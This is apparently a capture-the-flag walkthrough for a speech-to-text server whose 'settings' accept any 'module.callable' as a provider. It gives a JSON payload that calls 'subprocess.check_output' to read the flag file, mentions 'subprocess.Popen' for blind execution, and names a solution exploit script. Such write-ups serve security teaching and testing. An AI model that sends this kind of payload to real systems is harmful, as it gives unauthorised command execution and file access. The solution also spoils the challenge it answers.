# Walkthrough

1. `settings` names providers: `whisper`, `deepgram`, `piper`. Any other name is treated as `module.callable`.
2. Send `{"stt": "subprocess.check_output", "stt_args": {"args": ["cat", "FLAG"]}}`. The server imports `subprocess`, calls `check_output(args=["cat","FLAG"])` and prints the result in the session summary.
3. `subprocess.Popen` works as well for blind execution. The server's working directory holds `FLAG`.

Run it: `python solution/exploit.py`
